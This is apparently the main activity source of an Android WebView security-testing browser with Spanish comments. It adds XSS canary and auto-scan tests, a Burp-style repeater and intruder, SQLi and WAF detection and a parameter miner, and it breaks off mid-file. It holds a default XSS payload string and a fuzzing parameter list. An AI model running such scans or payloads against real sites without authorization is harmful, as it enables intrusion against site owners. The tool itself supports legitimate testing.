package com.zapia.debugbrowser;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Process;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.inputmethod.EditorInfo;
import android.webkit.CookieManager;
import android.webkit.ConsoleMessage;
import android.webkit.JsPromptResult;
import android.webkit.JsResult;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceRequest;
import android.webkit.WebResourceResponse;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.EditText;
import android.widget.HorizontalScrollView;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.Manifest;
import android.app.AlertDialog;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Build;
import android.provider.Settings;
import android.widget.Toast;

import com.airbnb.lottie.LottieAnimationView;
import com.airbnb.lottie.LottieComposition;
import com.airbnb.lottie.LottieCompositionFactory;

import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.ArrayList;
import java.util.Enumeration;
import java.util.List;
import java.util.Locale;

public class MainActivity extends Activity {
    private WebView webView;
    private EditText address, filterInput;
    private LinearLayout panelContent;
    private TextView status;
    private String activePanel = "CONSOLA";
    // Registro del dispositivo (v1.1.0): instancia perezosa del manager
    // (solo lectura desde el panel) y último resultado de la verificación
    // de la cadena de hash.
    private DeviceRegistryManager deviceManager;
    private String deviceChainStatus;
    // Paleta azul neón (v3.1): un solo sitio para los colores de la barra
    // de herramientas y de los títulos de sección de las herramientas.
    // NEON_BLUE es el acento principal; la pestaña activa lleva fondo
    // neón con texto casi negro (#04121F) para que el contraste sea alto
    // y el texto siga legible. Las inactivas usan azul grisáceo (#7FB8E6)
    // sobre el azul profundo de la barra (#0A1628). El fondo general de
    // la app se mantiene en #14171D y los colores semánticos (rojo de
    // error, verde de OK, ámbar de aviso, gris de texto) no cambian.
    private static final int NEON_BLUE = Color.parseColor("#00E5FF");
    private static final int NEON_BLUE_ELECTRIC = Color.parseColor("#00BFFF");
    private static final int NEON_TOOLBAR_BG = Color.parseColor("#0A1628");
    private static final int NEON_BLUE_INACTIVE = Color.parseColor("#7FB8E6");
    private static final int NEON_BLUE_ON_NEON = Color.parseColor("#04121F");
    private static final int NEON_BLUE_HEADING = Color.parseColor("#00E5FF");
    private final java.util.LinkedHashMap<String, Button> toolButtons = new java.util.LinkedHashMap<>();
    private final List<String> consoleRecords = new ArrayList<>();
    private final List<String> networkRecords = new ArrayList<>();
    private final List<String> cdpNetworkRecords = new ArrayList<>();
    private static final int MAX_RECORDS = 400;
    // Rendimiento del panel: antes cada evento de red/consola reconstruía el
    // panel completo en el hilo principal (hasta 400 TextView + re-parsear el
    // Lottie de 526 KB en cada repintado), lo que congelaba la app al cargar
    // páginas con muchos recursos. Ahora los repintados se agrupan, se limita
    // el número de filas dibujadas y el Lottie se parsea una sola vez.
    private static final int MAX_RENDERED_ROWS = 100;
    private static final long RENDER_DEBOUNCE_MS = 120;
    private final Handler uiHandler = new Handler(Looper.getMainLooper());
    private final Runnable renderRunnable = new Runnable() {
        @Override public void run() { renderPending = false; renderPanel(); }
    };
    private boolean renderPending;
    // Animaciones Lottie: en v1.1 se reutilizaba una única vista por animación
    // y los paneles dejaron de funcionar (solo quedaba la consola). La vista
    // reutilizada se desmontaba y volvía a montar en cada repintado, con la
    // composición cargándose de forma asíncrona entre medias. Ahora cada
    // repintado crea una vista nueva, como en v1.0, y lo que se cachea es la
    // composición ya parseada, así no se vuelve a parsear el JSON de 526 KB.
    private LottieComposition loadingComposition;
    private LottieComposition emptyComposition;
    private boolean loadingCompositionRequested;
    private boolean emptyCompositionRequested;
    private float lastTouchX, lastTouchY;
    private CdpNetworkClient cdpNetworkClient;
    private String jsExpression = "";
    private String jsBundlesSummary;
    private String jsBundlesJson;
    private java.util.ArrayList<String> jsPayloadLabels = new java.util.ArrayList<>();
    private java.util.ArrayList<String> jsPayloadValues = new java.util.ArrayList<>();
    private String jsGenSourceResult;
    private String jsSinkResults;
    private boolean jsSinkAnalyzing;
    private java.util.ArrayList<String[]> jsSinkFindings = new java.util.ArrayList<>();
    private java.util.LinkedHashMap<String, java.util.ArrayList<String>> dnsResults = new java.util.LinkedHashMap<>();
    private java.util.HashSet<String> dnsExpanded = new java.util.HashSet<>();
    private boolean dnsResolving;
    // OWASP (v1.7): canario, cobertura, caracteres, WAF, CSP y cookies.
    private String canaryToken = "testxss9988";
    private String canaryResults;
    private String canarySearchTarget;
    private String probeResults;
    private String wafResults;
    private String cspResults;
    private String cookieResults;
    private java.util.HashSet<String> owaspExpanded = new java.util.HashSet<>();
    private String coverageInputsJson;
    private boolean coverageDiscovering;
    private java.util.ArrayList<String> coverageFormFields = new java.util.ArrayList<>();
    private java.util.ArrayList<String> coverageGetParams = new java.util.ArrayList<>();
    private java.util.ArrayList<String> coverageCookies = new java.util.ArrayList<>();
    private java.util.ArrayList<String> coverageJsonFields = new java.util.ArrayList<>();
    private java.util.HashSet<String> coverageTested = new java.util.HashSet<>();
    private java.util.LinkedHashMap<String, String> coverageResults = new java.util.LinkedHashMap<>();
    private String coveragePageKey;
    private String coveragePendingTest;
    private String coveragePendingKind;
    private String coveragePendingPageKey;
    private String coverageUaBackup;
    private String pageSinkResults;
    private int jsSinkPayloadCount;
    private java.util.ArrayList<String> jsPayloadContexts = new java.util.ArrayList<>();
    private String xssTestContext;
    private java.util.LinkedHashMap<String, Integer> contextTests = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, Integer> contextHits = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, Integer> canaryContextCounts = new java.util.LinkedHashMap<>();
    private int lastHttpErrorCode;
    private String lastHttpErrorUrl;
    private int lastHttpErrorSeq;
    private String lastNetworkError;
    private int lastNetworkErrorSeq;
    private boolean wafChecking;
    private boolean cspAnalyzing;
    // Repetidor y Decodificador estilo Burp (v1.9).
    private String repeaterMethod = "GET";
    private String repeaterUrl = "";
    private java.util.ArrayList<String[]> repeaterParams = new java.util.ArrayList<>();
    private String repeaterHeaders = "";
    private String repeaterBody = "";
    private String repeaterResult;
    private boolean repeaterSending;
    private java.util.ArrayList<String[]> repeaterRecent = new java.util.ArrayList<>();
    private String decoderInput = "";
    private String decoderOutput;
    // Escaneo automático y autollenado (v2.0).
    private boolean scanRunning;
    private boolean scanAwaitingDiscover;
    private java.util.ArrayList<String> scanSteps = new java.util.ArrayList<>();
    private int scanStepIndex;
    private int scanStepId;
    private int scanCurrentId;
    // Panel redimensionable (v3.9): el panel inferior ya no reparte la
    // pantalla al 50% con el WebView. Tres alturas (colapsado = solo la
    // barra de pestañas, mitad, expandido) con tirador de arrastre y
    // persistencia en SharedPreferences. Durante un escaneo el panel se
    // colapsa solo para que se vea la página y se restaura al terminar.
    private LinearLayout rootLayout;
    private LinearLayout panelLayout;
    private HorizontalScrollView toolScrollView;
    private Button panelToggleButton;
    private static final float PANEL_HALF = 0.40f;
    private static final float PANEL_EXPANDED = 0.70f;
    private float panelHeightFraction = 0.5f;
    private boolean panelHidden;
    private boolean panelCollapsedForScan;
    private float panelFractionBeforeScan = 0.5f;
    private float panelDragStartY;
    private float panelDragStartFraction;
    // Auto-XSS (v3.9): escaneo automático de página con canario ALEATORIO
    // por escaneo (no el canario fijo editable). Solo parámetros de la URL
    // y campos de formularios GET, uno por uno, recargando la página en
    // cada intento. No envía formularios POST, de pago ni de login: esos
    // puntos quedan como OMITIDO en el reporte. Límites heredados del
    // escaneo v2.0: máx. 8 entradas y máx. 4 payloads de ejecución.
    private boolean autoScanOnLoad;
    private boolean autoXssRunning;
    private String autoXssCanary;
    private String autoXssUrl;
    private String lastAutoScanUrl;
    private String autoXssStatus;
    private java.util.ArrayList<String> autoXssEntries = new java.util.ArrayList<>();
    private int autoXssIndex;
    private boolean autoXssExecPhase;
    private java.util.ArrayList<String> autoXssExecKeys = new java.util.ArrayList<>();
    private int autoXssExecIndex;
    private String autoXssPendingKey;
    private String autoXssPendingKind;
    private int autoXssPendingNetStart;
    private int autoXssPendingCdpStart;
    private java.util.LinkedHashMap<String, String> autoXssResults = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> autoXssEvidence = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> autoXssLeaks = new java.util.LinkedHashMap<>();
    private java.util.ArrayList<String> autoXssFindings = new java.util.ArrayList<>();
    private int autoXssNotReflected;
    private int autoXssEncoded;
    private int autoXssUnescaped;
    private int autoXssExecuted;
    private int autoXssOmitted;
    private static final String AUTO_XSS_PROBE_CHARS = "\"'<>/%\\=";
    private static final int AUTO_XSS_MAX_ENTRIES = 8;
    private static final int AUTO_XSS_MAX_PAYLOADS = 4;

    // ---------- Param Miner (v3.10) ----------
    // Descubre parámetros ocultos que el backend acepta aunque no se
    // vean en la interfaz móvil. Fuentes, en orden: (a) parámetros
    // visibles en la URL y en formularios, (b) parámetros en las
    // peticiones del registro de red / CDP hacia el backend, (c)
    // nombres en los bundles JS escaneados y en respuestas JSON
    // vistas, (d) lista corta embebida de nombres comunes (máx. 50
    // candidatos por escaneo, sin descargar wordlists externas).
    // Prueba: solo GET contra la URL de la página actual, con un
    // canario aleatorio (el de v3.9) como valor, comparando con una
    // línea base sin el parámetro. Los endpoints POST quedan como
    // OMITIDO: nunca se envían formularios de pago ni de login y no
    // se modifica nada en el backend. Limitación conocida: el
    // registro de red no guarda cuerpos de petición (WebView no los
    // expone en shouldInterceptRequest y el CDP solo registra
    // método/URL/estado), así que la fuente (b) solo aporta nombres
    // de la query de esas peticiones, no de sus cuerpos
    // form-urlencoded/JSON. Los hosts backend solo aportan nombres:
    // las peticiones de prueba solo van a la página actual.
    private static final int PARAM_MINER_MAX_CANDIDATES = 50;
    private static final int PARAM_MINER_PAUSE_MS = 400;
    private static final String[] PARAM_MINER_COMMON = {
        "debug", "test", "admin", "id", "user", "token", "page", "limit",
        "offset", "sort", "order", "filter", "search", "q", "callback",
        "redirect", "lang", "locale", "category", "tag", "type", "status",
        "state", "mode", "view", "action", "format", "version", "api_key",
        "key", "session", "auth", "role", "email", "name", "title",
        "content", "data", "value", "item", "product", "count", "cursor",
        "start", "end", "date", "from", "to", "query", "ref"
    };
    private boolean paramMinerRunning;
    private String paramMinerStatus;
    private String paramMinerUrl;
    private String paramMinerCanary;
    private int paramMinerBaselineCode = -1;
    private int paramMinerBaselineLen = -1;
    private int paramMinerRequests;
    private int paramMinerAccepted;
    private int paramMinerReflected;
    private int paramMinerIgnored;
    private int paramMinerOmitted;
    private java.util.LinkedHashMap<String, String> paramMinerSource = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> paramMinerResults = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> paramMinerEvidence = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> paramMinerEndpoint = new java.util.LinkedHashMap<>();
    private java.util.ArrayList<String> paramMinerOmittedList = new java.util.ArrayList<>();
    private java.util.ArrayList<String> paramMinerFindings = new java.util.ArrayList<>();
    private java.util.LinkedHashSet<String> paramMinerKnown = new java.util.LinkedHashSet<>();
    private java.util.LinkedHashSet<String> paramMinerAllowedHosts = new java.util.LinkedHashSet<>();

    // Terminal de ejecución (v3.2): registro en vivo de cada envío
    // (tecnologías, cabeceras, WAF, Intruso, sondeos del escaneo y
    // pruebas de parámetros), con líneas de colores estilo consola.
    private java.util.ArrayList<String> terminalLines = new java.util.ArrayList<>();
    private java.util.ArrayList<Integer> terminalColors = new java.util.ArrayList<>();
    private android.widget.TextView terminalView;
    private android.widget.ScrollView panelScroll;
    private boolean terminalRunning;
    // v3.4: detección SQLi (solo detección, sin extracción).
    private boolean sqliDetectRunning;
    // v3.5: ideas de FZZ reimplementadas en Java (NO se copia código
    // Python): recon acotado, auto-parámetros, safe-checks no
    // destructivos, reducción de falsos positivos por firmas base y
    // reporte con confianza. Indicadores, nunca prueba de explotación.
    private boolean fzzReconRunning;
    private boolean fzzReconDone;
    private String fzzReconProfile;
    private String fzzReconUrl;
    private long fzzReconMs;
    private boolean fzzBaselineHas49;
    private java.util.HashSet<String> fzzBaselineSignatures = new java.util.HashSet<>();
    private java.util.ArrayList<String> fzzAutoParams = new java.util.ArrayList<>();
    private boolean fzzAutoParamsDone;
    private boolean fzzSafeRunning;
    private boolean fzzSafeExecuted;
    private int fzzSafeRequests;
    private int fzzSafeMaxRequests = 50;
    private java.util.ArrayList<String> fzzFindings = new java.util.ArrayList<>();
    private String fzzSafeStatus;
    private boolean fzzSastRunning;
    private String fzzSastResults;
    private java.util.ArrayList<String> fzzSastFindings = new java.util.ArrayList<>();
    private String intruderUa;
    private String scanStatus;
    private java.util.ArrayList<String> scanFindings = new java.util.ArrayList<>();
    // v3.3: deduplicación y severidad por evidencia. Cada hallazgo tiene
    // una clave estable (sin índice de formulario ni nº de envío): si se
    // repite, solo sube "veces visto" en vez de crear otra línea.
    private java.util.LinkedHashMap<String, Integer> scanFindingSeen = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, Integer> scanFindingIndex = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> scanFindingCtx = new java.util.LinkedHashMap<>();
    private java.util.LinkedHashMap<String, String> scanFindingDirect = new java.util.LinkedHashMap<>();
    private String scanWafNote;
    private String scanCspValue;
    // v3.3 (D): el registro de red colapsa recursos estáticos por defecto.
    private boolean showCollapsedNetwork;
    private int scanReflected;
    private int scanVuln;
    private java.util.LinkedHashMap<String, String> coverageContexts = new java.util.LinkedHashMap<>();
    private String autofillResults;
    // Reorganización v3.0: la app deja de ser un depurador genérico y pasa
    // a ser una herramienta de pruebas de seguridad. Pestañas: Consola,
    // Solicitudes, Repetidor, OWASP, JS, Recon, VPN y Reporte.
    private java.util.HashSet<String> reconExpanded = new java.util.HashSet<>();
    private String repeaterView = "rep";
    // Intruso (v3.0).
    private String intruderParam = "";
    private String intruderList = "xss";
    private String intruderCustom = "";
    private boolean intruderRunning;
    private java.util.ArrayList<String[]> intruderResults = new java.util.ArrayList<>();
    private java.util.ArrayList<String> intruderFindings = new java.util.ArrayList<>();
    private int intruderBaselineStatus = -1;
    private int intruderBaselineLength = -1;
    private String intruderStatus;
    // Intruso v3.7: modos de ataque estilo Burp, puntos de la página
    // cargada, segunda lista e hilos concurrentes.
    private String intruderMode = "sniper";
    private String intruderList2 = "sqli";
    private String intruderCustom2 = "";
    private java.util.HashSet<String> intruderPoints = new java.util.HashSet<>();
    private int intruderThreads = 1;
    private String tlsResults;
    private boolean tlsChecking;
    // Tombstones (v3.8): lector nativo de cierres del proceso (API 30+)
    // y del renderer del WebView (API 26+). Sin dependencias externas.
    private static final String TOMBSTONE_DIR = "tombstones";
    private static final int MAX_TOMBSTONES = 20;
    private static final int TOMBSTONE_PREVIEW_LINES = 100;
    private String tombstonePreviewName;
    // Mapa del sitio y tecnologías (v3.0, Recon).
    private boolean crawlRunning;
    private java.util.ArrayList<String[]> crawlResults = new java.util.ArrayList<>();
    private String crawlStatus;
    private String techResults;
    private boolean techAnalyzing;
    // Cabeceras de seguridad (v3.0).
    private String securityHeadersResults;
    private String xssPayload = "<img src=x onerror=alert('XSS')>";
    private String xssTestResult;
    private String xssAlertText;
    private boolean xssTestActive;

    /** Repintado agrupado para fuentes de alta frecuencia (red, consola, CDP). */
    private void requestRender() {
        if (renderPending) return;
        renderPending = true;
        uiHandler.postDelayed(renderRunnable, RENDER_DEBOUNCE_MS);
    }

    /** Repintado inmediato para acciones directas del usuario. */
    private void renderNow() {
        uiHandler.removeCallbacks(renderRunnable);
        renderPending = false;
        renderPanel();
    }

    @Override public void onCreate(Bundle state) {
        super.onCreate(state);
        buildUi();
        WebView.setWebContentsDebuggingEnabled(BuildConfig.DEBUG);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.setWebViewClient(new WebViewClient() {
            @Override public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) { return false; }
            @Override public WebResourceResponse shouldInterceptRequest(WebView view, WebResourceRequest request) {
                WebResourceResponse response = super.shouldInterceptRequest(view, request);
                if (request != null) {
                    String method = request.getMethod();
                    String url = request.getUrl().toString();
                    String resource = request.isForMainFrame() ? "DOCUMENTO" : "RECURSO";
                    String result = response == null ? "Estado HTTP no expuesto por WebView" : ("HTTP " + response.getStatusCode() + " " + response.getMimeType());
                    addNetwork(String.format(Locale.US, "%s  %s  %s\n%s", method, resource, url, result));
                    synchronized (repeaterRecent) {
                        repeaterRecent.add(new String[]{method, url});
                        while (repeaterRecent.size() > 50) repeaterRecent.remove(0);
                    }
                }
                return response;
            }
            @Override public void onPageFinished(WebView view, String url) {
                address.setText(url);
                status.setText("Listo");
                addConsole("INFO", "Página cargada: " + url, "browser");
                // Pruebas OWASP que esperan a que la página cargue (canario
                // o sonda de caracteres): se completan 1,2 s después.
                if (coveragePendingTest != null) {
                    final String pending = coveragePendingTest;
                    final String kind = coveragePendingKind;
                    webView.postDelayed(() -> {
                        if (coveragePendingTest == null || !coveragePendingTest.equals(pending)) return;
                        coveragePendingTest = null;
                        coveragePendingKind = null;
                        if ("probe".equals(kind)) analyzeProbeChars(pending);
                        else if ("scanpayload".equals(kind)) completeScanPayload(pending);
                        else completeCanarySearch(pending);
                    }, 1200);
                }
                String key = pageCoverageKey();
                if (coveragePendingTest == null && key != null && coveragePageKey != null && !coveragePageKey.equals(key)) clearCoverageState();
                if (key != null) coveragePageKey = key;
                // Auto-XSS (v3.9): la prueba pendiente de este escaneo se
                // analiza 1,2 s después de cargar, como el canario manual.
                if (autoXssPendingKey != null) {
                    final String pendingKey = autoXssPendingKey;
                    final String pendingKind = autoXssPendingKind;
                    webView.postDelayed(() -> {
                        if (!autoXssRunning || autoXssPendingKey == null || !autoXssPendingKey.equals(pendingKey)) return;
                        autoXssPendingKey = null;
                        autoXssPendingKind = null;
                        if ("exec".equals(pendingKind)) analyzeAutoXssExecution(pendingKey);
                        else analyzeAutoXssReflection(pendingKey);
                    }, 1200);
                }
                maybeAutoScanOnLoad(url);
            }
            // Errores del marco principal: 403 y cortes de conexión que
            // delatan un WAF o una regla de bloqueo activo.
            @Override public void onReceivedHttpError(WebView view, WebResourceRequest request, WebResourceResponse errorResponse) {
                if (request != null && request.isForMainFrame() && errorResponse != null) {
                    lastHttpErrorCode = errorResponse.getStatusCode();
                    lastHttpErrorUrl = request.getUrl().toString();
                    lastHttpErrorSeq++;
                }
            }
            @Override public void onReceivedError(WebView view, WebResourceRequest request, android.webkit.WebResourceError error) {
                if (request != null && request.isForMainFrame() && error != null) {
                    lastNetworkError = error.getDescription() == null ? "Error de red" : error.getDescription().toString();
                    lastNetworkErrorSeq++;
                }
            }
            // Tombstones (v3.8): el renderer del WebView murió o el sistema
            // lo eliminó (normalmente por falta de memoria). El proceso de
            // la app sigue vivo.
            // Semántica oficial (developer.android.com, guía "Handle WebView
            // termination" y referencia de WebViewClient): devolver true =
            // la app se hace cargo y sigue viva; devolver false = el sistema
            // mata la app si el renderer fue eliminado, o la hace crashear
            // si el renderer crasheó. Se devuelve true porque BrowserDebug
            // es una herramienta de diagnóstico: el registro solo sirve si
            // la app sigue viva para leerlo en Reporte. La guía oficial
            // recomienda destruir el WebView muerto y recrearlo; aquí no se
            // recrea para no tocar el layout: ese WebView queda inutilizable
            // y hay que reiniciar la app para navegar de nuevo. Recrearlo
            // queda como pendiente.
            @Override public boolean onRenderProcessGone(WebView view, android.webkit.RenderProcessGoneDetail detail) {
                boolean crashed = detail != null && detail.didCrash();
                String url = view == null ? null : view.getUrl();
                String now = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.US).format(new java.util.Date());
                String stamp = new java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.US).format(new java.util.Date());
                String text = "Renderer del WebView terminado\n"
                        + "Fecha: " + now + "\n"
                        + "URL: " + (url == null ? "sin página" : url) + "\n"
                        + "didCrash: " + crashed + (crashed ? " (el renderer crasheó)" : " (el sistema lo eliminó, normalmente por falta de memoria)") + "\n";
                saveTombstoneFile("render-gone_" + stamp + ".txt", text);
                addConsole("ERROR", "Renderer del WebView terminado (" + (crashed ? "crash" : "eliminado por el sistema") + ") · URL: " + (url == null ? "sin página" : url) + " · registro guardado en tombstones/", "webview");
                Toast.makeText(MainActivity.this, "Renderer del WebView terminado: registro guardado", Toast.LENGTH_SHORT).show();
                return true;
            }
        });
        webView.setWebChromeClient(new WebChromeClient() {
            @Override public boolean onConsoleMessage(ConsoleMessage message) {
                addConsole(message.messageLevel().name(), message.message(), message.sourceId() + ":" + message.lineNumber());
                return true;
            }
            // Durante una prueba XSS los diálogos se capturan en vez de
            // mostrarse, para detectar la ejecución sin bloquear la interfaz.
            @Override public boolean onJsAlert(WebView view, String url, String message, JsResult result) {
                if (xssTestActive) { xssAlertText = message; result.confirm(); return true; }
                return super.onJsAlert(view, url, message, result);
            }
            @Override public boolean onJsConfirm(WebView view, String url, String message, JsResult result) {
                if (xssTestActive) { xssAlertText = message; result.confirm(); return true; }
                return super.onJsConfirm(view, url, message, result);
            }
            @Override public boolean onJsPrompt(WebView view, String url, String message, String defaultValue, JsPromptResult result) {
                if (xssTestActive) { xssAlertText = message; result.confirm(""); return true; }
                return super.onJsPrompt(view, url, message, defaultValue, result);
            }
            @Override public void onProgressChanged(WebView view, int progress) {
                status.setText(progress < 100 ? "Cargando " + progress + "%" : "Listo");
            }
        });
        webView.setOnTouchListener((v, event) -> {
            if (event.getAction() == MotionEvent.ACTION_UP) { lastTouchX = event.getX(); lastTouchY = event.getY(); }
            return false;
        });
        if (BuildConfig.DEBUG) {
            cdpNetworkClient = new CdpNetworkClient(Process.myPid(), new CdpNetworkClient.Listener() {
                @Override public void onStatus(String message) { addConsole("CDP", message, "cdp-network"); }
                @Override public void onNetworkRecord(String record) { addCdpNetwork(record); }
            });
            cdpNetworkClient.start();
        }
        webView.loadUrl("https://example.com");
        // v3.8: recoge en segundo plano los tombstones de cierres nativos
        // anteriores del propio proceso. Nunca bloquea el arranque.
        collectNativeTombstones();
    }

    private void buildUi() {
        LinearLayout root = new LinearLayout(this); root.setOrientation(LinearLayout.VERTICAL); root.setBackgroundColor(Color.rgb(20, 23, 29));
        loadPanelPrefs();
        rootLayout = root;
        // Android 15+ (targetSdk 35) impone edge-to-edge: sin esto la barra
        // superior (‹ › URL Ir) queda dibujada bajo la barra de estado y no
        // se puede tocar ni leer. Se aplica el inset de las barras del
        // sistema como padding del raíz, arriba y abajo.
        root.setOnApplyWindowInsetsListener((v, insets) -> {
            v.setPadding(v.getPaddingLeft(), insets.getSystemWindowInsetTop(), v.getPaddingRight(), insets.getSystemWindowInsetBottom());
            return insets;
        });
        LinearLayout bar = new LinearLayout(this); bar.setGravity(Gravity.CENTER_VERTICAL); bar.setPadding(dp(4), dp(4), dp(4), dp(4));
        Button back = button("‹"); back.setOnClickListener(v -> { if (webView.canGoBack()) webView.goBack(); });
        Button forward = button("›"); forward.setOnClickListener(v -> { if (webView.canGoForward()) webView.goForward(); });
        address = new EditText(this); address.setSingleLine(true); address.setTextColor(Color.WHITE); address.setHintTextColor(Color.LTGRAY); address.setHint("URL o búsqueda"); address.setTextSize(14); address.setPadding(dp(9), 0, dp(9), 0); address.setBackgroundColor(Color.rgb(43, 48, 58)); address.setImeOptions(EditorInfo.IME_ACTION_GO);
        address.setOnEditorActionListener((v, actionId, event) -> { if (actionId == EditorInfo.IME_ACTION_GO) { navigate(address.getText().toString()); return true; } return false; });
        Button go = button("Ir"); go.setOnClickListener(v -> navigate(address.getText().toString()));
        bar.addView(back, new LinearLayout.LayoutParams(dp(38), dp(44))); bar.addView(forward, new LinearLayout.LayoutParams(dp(38), dp(44))); bar.addView(address, new LinearLayout.LayoutParams(0, dp(44), 1)); bar.addView(go, new LinearLayout.LayoutParams(dp(44), dp(44))); root.addView(bar);

        webView = new WebView(this); root.addView(webView, new LinearLayout.LayoutParams(-1, 0, 1));
        LinearLayout tools = new LinearLayout(this); tools.setGravity(Gravity.CENTER_VERTICAL); tools.setPadding(dp(3), 0, dp(3), 0); tools.setBackgroundColor(NEON_TOOLBAR_BG);
        // v3.9: botón fijo para ocultar/mostrar todo el panel. Está fuera
        // de toolButtons (no es una pestaña) y siempre es el primero de la
        // barra, así que se puede recuperar el panel aunque esté colapsado.
        Button panelToggle = button("▾ Panel"); panelToggle.setTextSize(10);
        panelToggle.setOnClickListener(v -> { panelHidden = !panelHidden; if (!panelHidden && panelHeightFraction <= 0.01f) panelHeightFraction = PANEL_HALF; applyPanelHeight(); savePanelPrefs(); });
        panelToggleButton = panelToggle;
        tools.addView(panelToggle, new LinearLayout.LayoutParams(dp(72), dp(38)));
        addTool(tools, "CONSOLA", "Consola"); addTool(tools, "RED", "Solicitudes"); addTool(tools, "REPETIDOR", "Repetidor");
        addTool(tools, "OWASP", "OWASP"); addTool(tools, "JS", "JS y bundles"); addTool(tools, "RECON", "Recon");
        addTool(tools, "VPN", "VPN"); addTool(tools, "REPORTE", "Reporte"); addTool(tools, "TERMINAL", "Terminal"); addTool(tools, "PARAMMINER", "Param Miner"); addTool(tools, "DISPOSITIVO", "Dispositivo");
        HorizontalScrollView toolScroll = new HorizontalScrollView(this); toolScroll.setHorizontalScrollBarEnabled(true); toolScrollView = toolScroll; toolScroll.addView(tools); root.addView(toolScroll, new LinearLayout.LayoutParams(-1, dp(42)));

        LinearLayout panel = new LinearLayout(this); panel.setOrientation(LinearLayout.VERTICAL); panel.setBackgroundColor(Color.rgb(15,17,21));
        panelLayout = panel;
        // v3.9: tirador de arrastre en el borde superior del panel. Al
        // soltar, la altura se ajusta a la más cercana de colapsado (0),
        // mitad (0,40) o expandido (0,70) y se guarda. Arrastrar hacia
        // arriba agranda el panel; hacia abajo lo achica.
        TextView dragHandle = new TextView(this);
        dragHandle.setText("━━━  arrastra para redimensionar  ━━━");
        dragHandle.setGravity(Gravity.CENTER); dragHandle.setTextColor(Color.rgb(127, 184, 230)); dragHandle.setTextSize(10);
        dragHandle.setBackgroundColor(Color.rgb(27, 42, 58)); dragHandle.setPadding(0, dp(4), 0, dp(4));
        dragHandle.setOnTouchListener((v, event) -> {
            if (rootLayout == null || rootLayout.getHeight() <= 0) return true;
            if (event.getAction() == MotionEvent.ACTION_DOWN) {
                panelDragStartY = event.getRawY();
                panelDragStartFraction = panelHeightFraction;
                return true;
            }
            if (event.getAction() == MotionEvent.ACTION_MOVE) {
                float frac = panelDragStartFraction - (event.getRawY() - panelDragStartY) / rootLayout.getHeight();
                panelHeightFraction = Math.max(0f, Math.min(0.75f, frac));
                panelHidden = false;
                applyPanelHeight();
                return true;
            }
            if (event.getAction() == MotionEvent.ACTION_UP || event.getAction() == MotionEvent.ACTION_CANCEL) {
                if (panelHeightFraction < 0.20f) panelHeightFraction = 0f;
                else if (panelHeightFraction < 0.55f) panelHeightFraction = PANEL_HALF;
                else panelHeightFraction = PANEL_EXPANDED;
                applyPanelHeight();
                savePanelPrefs();
                return true;
            }
            return true;
        });
        panel.addView(dragHandle, new LinearLayout.LayoutParams(-1, dp(28)));
        LinearLayout header = new LinearLayout(this); header.setGravity(Gravity.CENTER_VERTICAL); header.setPadding(dp(8), dp(2), dp(5), dp(2));
        TextView title = new TextView(this); title.setText("Inspector"); title.setTextColor(Color.WHITE); title.setTextSize(13);
        status = new TextView(this); status.setText("Listo"); status.setTextColor(Color.LTGRAY); status.setTextSize(11); status.setGravity(Gravity.RIGHT | Gravity.CENTER_VERTICAL);
        header.addView(title, new LinearLayout.LayoutParams(0, dp(32), 1)); header.addView(status, new LinearLayout.LayoutParams(dp(100), dp(32)));
        Button hidePanel = button("Ocultar"); hidePanel.setTextSize(11);
        hidePanel.setOnClickListener(v -> { panelHidden = true; applyPanelHeight(); savePanelPrefs(); });
        header.addView(hidePanel, new LinearLayout.LayoutParams(dp(64), dp(32))); panel.addView(header);
        filterInput = new EditText(this); filterInput.setSingleLine(true); filterInput.setTextColor(Color.WHITE); filterInput.setHintTextColor(Color.LTGRAY); filterInput.setHint("Filtrar registros"); filterInput.setTextSize(12); filterInput.setPadding(dp(8), 0, dp(8), 0); filterInput.setBackgroundColor(Color.rgb(43,48,58));
        filterInput.addTextChangedListener(new android.text.TextWatcher() { public void beforeTextChanged(CharSequence s,int st,int c,int a){} public void onTextChanged(CharSequence s,int st,int before,int count){ requestRender(); } public void afterTextChanged(android.text.Editable e){} });
        panel.addView(filterInput, new LinearLayout.LayoutParams(-1, dp(36)));
        ScrollView scroll = new ScrollView(this); panelScroll = scroll; panelContent = new LinearLayout(this); panelContent.setOrientation(LinearLayout.VERTICAL); panelContent.setPadding(dp(8), dp(3), dp(8), dp(24)); scroll.addView(panelContent); panel.addView(scroll, new LinearLayout.LayoutParams(-1, 0, 1));
        LinearLayout actions = new LinearLayout(this); actions.setGravity(Gravity.RIGHT);
        Button clear = button("Borrar"); clear.setTextSize(11); clear.setOnClickListener(v -> clearRecords());
        Button export = button("Exportar"); export.setTextSize(11); export.setOnClickListener(v -> exportRecords());
        actions.addView(clear, new LinearLayout.LayoutParams(dp(72), dp(34))); actions.addView(export, new LinearLayout.LayoutParams(dp(80), dp(34))); panel.addView(actions);
        root.addView(panel, new LinearLayout.LayoutParams(-1, 0, 1)); setContentView(root); applyPanelHeight(); root.requestApplyInsets(); renderNow();
    }

    private void addTool(LinearLayout row, String key, String label) {
